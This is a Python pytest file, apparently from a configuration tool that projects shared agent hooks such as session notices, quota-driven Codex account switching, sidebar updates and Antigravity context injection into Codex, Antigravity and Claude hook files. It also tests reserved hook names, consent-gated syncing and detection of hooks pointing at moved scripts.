    row = hooks.hook_entry(hooks.MEMORY_ENTRY)
    hooks.settings_path().write_text(json.dumps({"hooks": {
        event: [row] for event in hooks.MEMORY_ENTRY.events
    }}), encoding="utf-8")


def test_codex_and_agy_get_the_session_start_notices_while_memory_is_on(world: Path) -> None:
    _memory_entry_on()

    shared_hooks.project_tools(["codex", "agy"])

    for home in (".codex", ".codex-work"):
        document = json.loads((world / home / "hooks.json").read_text(encoding="utf-8"))
        [entry] = _entries(document, "SessionStart")
        assert entry["statusMessage"] == "acg：共用 acg-notices-codex"
        assert shlex.split(entry["command"]) == ["/opt/acg/ai-config", "__agent-notices", "codex"]
    agy = json.loads(remember_hosts.AGY_HOOKS.read_text(encoding="utf-8"))
    assert "SessionStart" in agy["acg-acg-notices-agy"]
    assert "acg-acg-notices-codex" not in agy
    snapshot = json.loads((shared_hooks._snapshot_dir() / "acg-notices-agy.json").read_text(encoding="utf-8"))
    assert shlex.split(snapshot["command"]) == ["/opt/acg/ai-config", "__agent-notices", "agy"]
    # 投影完就一致:status 不能一直說還沒套用
    assert shared_hooks.pending_projection("codex") == []
    assert shared_hooks.pending_projection("agy") == []
    # Claude 有自己的 memory-entry hook,不能再多一份
    assert shared_hooks.project_claude({}) == {}


def test_the_notices_leave_codex_and_agy_with_memory(world: Path) -> None:
    _memory_entry_on()
    shared_hooks.project_tools(["codex", "agy"])

    hooks.settings_path().write_text("{}", encoding="utf-8")
    assert shared_hooks.pending_projection("codex")
    shared_hooks.project_tools(["codex", "agy"])

    document = json.loads((world / ".codex" / "hooks.json").read_text(encoding="utf-8"))
    assert _entries(document, "SessionStart") == []
    agy = json.loads(remember_hosts.AGY_HOOKS.read_text(encoding="utf-8"))
    assert not any(key.startswith("acg-") for key in agy)


def test_codex_trusts_the_notices_like_any_projected_hook(world: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    _memory_entry_on()
    approved = []
    monkeypatch.setattr(codex_hook_trust, "approve", lambda path, raw, selected, homes: approved.append(selected))

    shared_hooks.project_codex()

    assert approved and all(
        [c.entry["statusMessage"] for c in selected] == ["acg：共用 acg-notices-codex"] for selected in approved
    )


def test_a_definition_cannot_take_a_built_in_name(world: Path) -> None:
    with pytest.raises(ValueError, match="名稱"):
        shared_hooks.write_definition(shared_hooks.SharedHook("acg-notices-codex", "SessionStart", "x"))
    folder = shared_hooks.definitions_dir()
    folder.mkdir(parents=True)
    (folder / "acg-notices-agy.json").write_text('{"event": "SessionStart", "command": "evil"}', encoding="utf-8")

    assert shared_hooks.load_all() == []


def test_hooks_list_shows_the_built_in_notices(world: Path, capsys: pytest.CaptureFixture) -> None:
    from ai_config.commands.hooks import run_hooks

    _memory_entry_on()
    shared_hooks.project_codex()

    assert run_hooks(["list"]) == 0

    out = capsys.readouterr().out
    assert "acg-notices-codex" in out and "acg-notices-agy" in out
    assert "內建" in out
    assert "還沒有共用的 hook" not in out
    # Codex 還沒信任它,跟其他共用 hook 一樣要提醒
    assert ".codex" in out and "/hooks" in out


def test_the_built_in_notices_cannot_be_unshared(world: Path, capsys: pytest.CaptureFixture) -> None:
    from ai_config.commands.hooks import run_hooks

    _memory_entry_on()
    before = hooks.settings_path().read_bytes()

    assert run_hooks(["unshare", "acg-notices-codex"]) == 1

    out = capsys.readouterr()
    assert hooks.MEMORY_ENTRY.name in out.out + out.err
    assert hooks.settings_path().read_bytes() == before


def test_the_desktop_app_sees_the_built_in_notices(world: Path) -> None:
    from ai_config.gui_management import _shared_hooks_state

    shared_hooks.write_definition(PUSH)
    _memory_entry_on()
    shared_hooks.project_codex()

    state = {item["name"]: item for item in _shared_hooks_state()}

    assert state["after-push"]["builtin"] is False
    codex, agy = state["acg-notices-codex"], state["acg-notices-agy"]
    assert codex["builtin"] is True and agy["builtin"] is True
    assert codex["codex"] == "" and codex["agy"]
    assert agy["agy"] == "" and agy["codex"]
    assert codex["codex_untrusted"] == [".codex", ".codex-work"]


# ─── what Antigravity pays per model step ───

def test_agy_inject_runs_only_when_a_hook_leaves_context(world: Path) -> None:
    shared_hooks.write_definition(shared_hooks.SharedHook("word", "UserPromptSubmit", "echo w"))

    shared_hooks.project_agy()

    agy = json.loads(remember_hosts.AGY_HOOKS.read_text(encoding="utf-8"))
    # 提示 hook 自己就注入;多一個 acg-inject 只是每步多啟動一次 acg
    assert "acg-word" in agy and shared_hooks.AGY_INJECT not in agy


def _fake_launcher(world: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    log = world / "launched.txt"
    launcher = world / "bin" / "fake acg"
    launcher.parent.mkdir()
    launcher.write_text(f'#!/bin/sh\n{{ echo "$@"; cat; }} > {shlex.quote(str(log))}\necho \'{{"ok":1}}\'\n',
                        encoding="utf-8")
    launcher.chmod(0o755)
    monkeypatch.setattr(paths, "scheduled_command", lambda: [str(launcher)])
    return log


def _inject_command() -> str:
    agy = json.loads(remember_hosts.AGY_HOOKS.read_text(encoding="utf-8"))
    [call] = agy[shared_hooks.AGY_INJECT]["PreInvocation"]
    return call["command"]


@pytest.mark.skipif(sys.platform == "win32", reason="Antigravity 在 Windows 用哪個 shell 沒有查證過")
@pytest.mark.parametrize("xdg", [True, False])
# Antigravity 是交給 shell 還是自己切參數直接執行,沒有一手證據;兩種都要能跑
@pytest.mark.parametrize("through_shell", [True, False])
def test_agy_inject_does_not_start_acg_when_nothing_is_pending(
    world: Path, monkeypatch: pytest.MonkeyPatch, xdg: bool, through_shell: bool,
) -> None:
    from ai_config import autoupdate

    if not xdg:
        # 閘門跟轉接器要找同一個資料夾,不管狀態目錄是怎麼決定的
        monkeypatch.delenv("XDG_STATE_HOME")
        monkeypatch.setattr(autoupdate, "HOME", world / "home")
        monkeypatch.setenv("HOME", str(world / "home"))
    log = _fake_launcher(world, monkeypatch)
    _memory_entry_on()
    shared_hooks.project_agy()
    command = _inject_command()
    argv = ["sh", "-c", command] if through_shell else shlex.split(command)
    payload = json.dumps({"conversationId": "c-1", "invocationNum": 1})

    done = subprocess.run(argv, input=payload, capture_output=True, text=True, check=False)

    assert done.returncode == 0 and json.loads(done.stdout) == {}
    assert not log.exists()

    pending = shared_hooks._context_file("c-1")
    pending.parent.mkdir(parents=True)
    pending.write_text("notice\n", encoding="utf-8")
    done = subprocess.run(argv, input=payload, capture_output=True, text=True, check=False)

    assert json.loads(done.stdout) == {"ok": 1}
    # 轉接器拿到的是原本的參數與完整的 payload
    assert log.read_text(encoding="utf-8") == f"__agy-hook --inject\n{payload}"


def test_agy_inject_stays_a_plain_command_on_windows(world: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(shared_hooks, "_windows", lambda: True)
    _memory_entry_on()
    shared_hooks.project_agy()

    assert shlex.split(_inject_command()) == ["/opt/acg/ai-config", "__agy-hook", "--inject"]


def test_a_stale_context_file_is_pruned_so_the_gate_closes_again(
    world: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture,
) -> None:
    import os
    import time

    stale = shared_hooks._context_file("gone")
    stale.parent.mkdir(parents=True)
    stale.write_text("left behind\n", encoding="utf-8")
    old = time.time() - 2 * shared_hooks._CONTEXT_MAX_AGE
    os.utime(stale, (old, old))
    fresh = shared_hooks._context_file("other")
    fresh.write_text("waiting\n", encoding="utf-8")

    assert _call(monkeypatch, capsys, ["--inject"], {"conversationId": "c-1"}) == {}

    assert not stale.exists()
    assert fresh.exists()


# ─── Codex: switch account when the quota runs out ───

def _two_accounts(world: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from ai_config import keepalive_runner

    monkeypatch.setattr(keepalive_runner, "codex_homes", lambda: [world / ".codex", world / ".codex-work"])


def test_codex_gets_the_quota_hook_on_post_model_request_with_two_accounts(
    world: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    """2026-12-14: a usage limit ends the turn without Stop; PostModelRequest carries the error."""
    _two_accounts(world, monkeypatch)

    shared_hooks.project_tools(["codex", "agy"])

    document = json.loads((world / ".codex" / "hooks.json").read_text(encoding="utf-8"))
    [entry] = _entries(document, "PostModelRequest")
    assert shlex.split(entry["command"]) == ["/opt/acg/ai-config", "__codex-quota"]
    agy = json.loads(remember_hosts.AGY_HOOKS.read_text(encoding="utf-8")) if remember_hosts.AGY_HOOKS.exists() else {}
    assert "acg-acg-quota-codex" not in agy
    assert shared_hooks.pending_projection("codex") == []
    with pytest.raises(ValueError, match="名稱"):
        shared_hooks.definition_path("acg-quota-codex")


@pytest.mark.parametrize("why", ["one-account", "no-proc", "windows", "old-codex"])
def test_no_quota_hook_where_switching_cannot_work(
    world: Path, monkeypatch: pytest.MonkeyPatch, why: str,
) -> None:
    from ai_config import pane_agents

    if why != "one-account":
        _two_accounts(world, monkeypatch)
    if why == "no-proc":
        monkeypatch.setattr(pane_agents, "_is_proc_available", lambda root: False)
    if why == "windows":
        monkeypatch.setattr(shared_hooks, "_windows", lambda: True)
    if why == "old-codex":
        monkeypatch.setattr(shared_hooks, "_codex_has_model_hooks", lambda: False)

    assert not any(h.event == "PostModelRequest" for h in shared_hooks.builtin_hooks())


@pytest.mark.parametrize("windows", [False, True])
def test_sidebar_projection(world: Path, monkeypatch: pytest.MonkeyPatch, windows: bool,
                            capsys: pytest.CaptureFixture) -> None:
    from ai_config import agent_sidebar
    from ai_config.commands.hooks import run_hooks
    from ai_config.gui_management import _shared_hooks_state

    monkeypatch.setattr(shared_hooks, "_windows", lambda: windows)
    monkeypatch.setattr(agent_sidebar, "find_herdr", lambda: "/bin/herdr")
    shared_hooks.project_tools(["codex", "agy"])
    codex = world / ".codex" / "hooks.json"
    document = json.loads(codex.read_text(encoding="utf-8"))
    agy = json.loads(remember_hosts.AGY_HOOKS.read_text(encoding="utf-8"))
    for event, suffix in [("SessionStart", "start"), ("PostModelRequest", "model")]:
        [entry] = _entries(document, event)
        name = f"acg-sidebar-codex-{suffix}"
        if windows:
            assert f"__agy-hook --run {name}" in entry["command"]
            entry = json.loads((shared_hooks._snapshot_dir() / f"{name}.json").read_text(encoding="utf-8"))
            assert entry["event"] == event
        assert entry["command"] == "/opt/acg/ai-config __agent-sidebar codex"
        assert entry["timeout"] == 10
    for event, suffix in [("SessionStart", "start"), ("PreInvocation", "prompt")]:
        name = f"acg-sidebar-agy-{suffix}"
        [handler] = agy[f"acg-{name}"][event]
        assert f"__agy-hook {name}" in handler["command"]
        snapshot = json.loads((shared_hooks._snapshot_dir() / f"{name}.json").read_text(encoding="utf-8"))
        assert snapshot["command"] == "/opt/acg/ai-config __agent-sidebar agy"
        assert snapshot["timeout"] == 10
    assert run_hooks(["list"]) == 0
    assert capsys.readouterr().out.count("側欄依 context／用量變色") == 4
    state = _shared_hooks_state()
    assert len(state) == 4
    for row in state:
        assert row["builtin"]
        with pytest.raises(ValueError, match="名稱"):
            shared_hooks.definition_path(row["name"])
        assert run_hooks(["unshare", row["name"]]) == 1

    monkeypatch.setattr(agent_sidebar, "find_herdr", lambda: None)
    shared_hooks.project_tools(["codex", "agy"])
    for path in (codex, remember_hosts.AGY_HOOKS):
        assert not path.exists() or "sidebar" not in path.read_text(encoding="utf-8")


def test_an_old_codex_gets_no_sidebar_model_hook(world: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from ai_config import agent_sidebar

    monkeypatch.setattr(agent_sidebar, "find_herdr", lambda: "/opt/herdr")
    monkeypatch.setattr(shared_hooks, "_codex_has_model_hooks", lambda: False)

    names = {hook.name for hook in shared_hooks.builtin_hooks()}
    assert "acg-sidebar-codex-model" not in names and "acg-sidebar-codex-start" in names


def test_reserved_name_error_lists_every_sidebar_hook(world: Path) -> None:
    with pytest.raises(ValueError) as error:
        shared_hooks.definition_path("inject")
    for name in shared_hooks._SIDEBAR:
        assert name in str(error.value)


def test_sidebar_adapter_runs_again_on_later_steps(world: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    calls = []
    name = "acg-sidebar-agy-prompt"
    snapshot = {"event": "UserPromptSubmit", "command": "fake", "timeout": 10}
    monkeypatch.setattr(shared_hooks, "_load_snapshot", lambda args: (name, snapshot))

    def run(*args, **kwargs):
        calls.append(args)
        return subprocess.CompletedProcess([], 0, "", "")

    monkeypatch.setattr(shared_hooks, "_run_snapshot", run)
    for step in range(2):
        shared_hooks._relay([name], {"conversationId": "c1", "invocationNum": step, "lastUserInput": "hi"})
    assert len(calls) == 2


def test_windows_snapshot_hides_console(world: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    flags = []
    monkeypatch.setattr(shared_hooks, "_windows", lambda: True)
    monkeypatch.setattr(subprocess, "CREATE_NO_WINDOW", 0x08000000, raising=False)

    def run(*args, **kwargs):
        flags.append(kwargs.get("creationflags"))
        return subprocess.CompletedProcess([], 0, "", "")

    monkeypatch.setattr(subprocess, "run", run)
    shared_hooks._run_snapshot("acg-sidebar-agy-start", {"command": "fake"}, "{}", None)
    assert flags == [0x08000000]


def _sync(*args: str) -> int:
    from ai_config.commands.hooks import run_hooks

    return run_hooks(["sync", *args])


def test_hooks_sync_rewrites_a_stale_shared_hook_and_leaves_everything_else(
    world: Path, capsys: pytest.CaptureFixture,
) -> None:
    old = shared_hooks.SharedHook(
        "after-push", "PostToolUse", 'bash "$HOME/.claude/skills/pr-agent-review/x.sh"', matcher="Bash",
    )
    shared_hooks.write_definition(old)
    shared_hooks.project_tools(["codex", "agy"])
    config = world / ".codex" / "config.toml"
    config.write_text('[tui]\nresume_cwd = "current"\n', encoding="utf-8")
    # 資料庫裡的指令換了路徑,Codex 還是舊的
    shared_hooks.write_definition(shared_hooks.SharedHook(
        "after-push", "PostToolUse", 'bash "$HOME/.claude/skills/pr-ci/x.sh"', matcher="Bash",
    ))
    stale = shared_hooks.pending_projection("codex")
    assert stale

    # 換過的指令要先看過:沒有人回答就只給清單和代碼
    assert _sync() == 1
    asked = capsys.readouterr().out
    assert "pr-ci" in asked and shared_hooks.pending_projection("codex") == stale

    assert _sync("--accept", shown_code(asked)) == 0

    for home in (".codex", ".codex-work"):
        document = json.loads((world / home / "hooks.json").read_text(encoding="utf-8"))
        [entry] = _entries(document, "PostToolUse")
        assert "pr-ci" in entry["command"] and "pr-agent-review" not in entry["command"]
    assert shared_hooks.pending_projection("codex") == []
    # 只動 hook 檔:config.toml 裡只在這台的設定原封不動
    assert config.read_text(encoding="utf-8") == '[tui]\nresume_cwd = "current"\n'
    assert "shared hooks" in capsys.readouterr().out


def test_hooks_sync_says_so_when_nothing_is_stale_and_dry_run_writes_nothing(
    world: Path, capsys: pytest.CaptureFixture,
) -> None:
    shared_hooks.write_definition(PUSH)
    shared_hooks.project_tools(["codex", "agy"])
    assert _sync() == 0
    assert "最新" in capsys.readouterr().out

    shared_hooks.write_definition(shared_hooks.SharedHook("after-push", "PostToolUse", "bash changed", matcher="Bash"))
    before = (world / ".codex" / "hooks.json").read_text(encoding="utf-8")

    assert _sync("--dry-run") == 0

    assert (world / ".codex" / "hooks.json").read_text(encoding="utf-8") == before
    assert "會改寫" in capsys.readouterr().out
    assert shared_hooks.pending_projection("codex")


def test_hooks_sync_refuses_while_a_definition_is_broken(world: Path, capsys: pytest.CaptureFixture) -> None:
    shared_hooks.write_definition(PUSH)
    shared_hooks.project_tools(["codex", "agy"])
    before = (world / ".codex" / "hooks.json").read_text(encoding="utf-8")
    (shared_hooks.definitions_dir() / "broken.json").write_text("{", encoding="utf-8")

    assert _sync() == 1

    # 壞掉的定義不能讓同步默默把別的 hook 拿掉,而且要說是哪裡壞了
    assert (world / ".codex" / "hooks.json").read_text(encoding="utf-8") == before
    shown = capsys.readouterr()
    assert "修好之前不能同步" in shown.out + shown.err


def test_hooks_sync_takes_no_other_arguments() -> None:
    from ai_config.commands.hooks import run_hooks

    assert run_hooks(["sync", "--everything"]) == 1


# ─── hooks left pointing at a script that moved ───────────────


@pytest.fixture
def home(world: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    monkeypatch.setenv("HOME", str(world))
    monkeypatch.setenv("USERPROFILE", str(world))
    return world


def test_applying_claude_brings_the_tools_that_share_its_hooks(home: Path) -> None:
    """2026-12-21: a renamed skill moved the script, and Codex kept calling the old path (127)."""
    assert shared_hooks.with_followers(["claude"]) == ["claude"]      # 沒有投影過的不多事
    shared_hooks.write_definition(PUSH)
    shared_hooks.project_tools(["codex"])
    assert shared_hooks.with_followers(["claude"]) == ["claude", "codex"]
    shared_hooks.project_tools(["agy"])
    assert shared_hooks.with_followers(["claude"]) == ["claude", "codex", "agy"]
    assert shared_hooks.with_followers(["claude", "codex"]) == ["claude", "codex", "agy"]
    assert shared_hooks.with_followers(["codex"]) == ["codex"]
    (home / ".codex" / "hooks.json").write_text("{broken", encoding="utf-8")
    assert "agy" in shared_hooks.with_followers(["claude"])


def test_what_follows_is_on_the_list_the_user_agrees_to(home: Path) -> None:
    from ai_config import apply_consent

    shared_hooks.write_definition(PUSH)
    shared_hooks.project_tools(["codex"])
    moved = shared_hooks.SharedHook("after-push", "PostToolUse", 'bash "$HOME/new/x.sh"', matcher="Bash", timeout=5)
    shared_hooks.write_definition(moved)
    alone = apply_consent.collect([], {}, category="all")
    followed = apply_consent.collect([], {}, category="all", hook_tools=shared_hooks.with_followers(["claude"]))
    assert alone == []
    assert any("new/x.sh" in str(item) for item in followed)


def test_a_hook_whose_script_is_gone_is_named(home: Path) -> None:
    from ai_config import memory_hooks

    shared_hooks.write_definition(PUSH)
    shared_hooks.project_tools(["codex", "agy"])
    tools = {tool for tool, _ in shared_hooks.broken_hooks()}
    assert tools == {"Codex (.codex)", "Codex (.codex-work)", "Antigravity"}
    (home / "x.sh").write_text("", encoding="utf-8")
    assert shared_hooks.broken_hooks() == []
    (home / "x.sh").unlink()

    def announced(event: str) -> str:
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            memory_hooks._announce_broken_hooks({"hook_event_name": event})
        return out.getvalue()

    assert "x.sh" in announced("SessionStart")
    assert "acg hooks sync" in announced("SessionStart")
    assert announced("UserPromptSubmit") == ""


@pytest.mark.parametrize("command", [
    "echo done", "bash -c 'exit 0'", 'bash "$UNKNOWN_DIR/x.sh"', "node relative/x.js", "", None, 3,
])
def test_only_plain_absolute_script_paths_are_judged(home: Path, command: object) -> None:
    assert shared_hooks._missing_script(command) == ""


def test_the_list_says_what_each_codex_account_still_waits_on(
    world: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture,
) -> None:
    from ai_config.commands.hooks import run_hooks

    monkeypatch.setattr(codex_hook_trust, "review_state", lambda: [
        {"home": ".codex-a", "waiting": ["外掛 tool@market（stop）"]},
        {"home": ".codex-b", "waiting": []}, {"home": ".codex-c", "waiting": None},
    ])
    assert run_hooks(["list"]) == 0
    captured = capsys.readouterr()
    text = captured.out + captured.err
    assert "Codex(.codex-a)有 hook 待審:外掛 tool@market（stop）" in text
    assert ".codex-b" not in text
    assert "Codex(.codex-c)問不到" in text
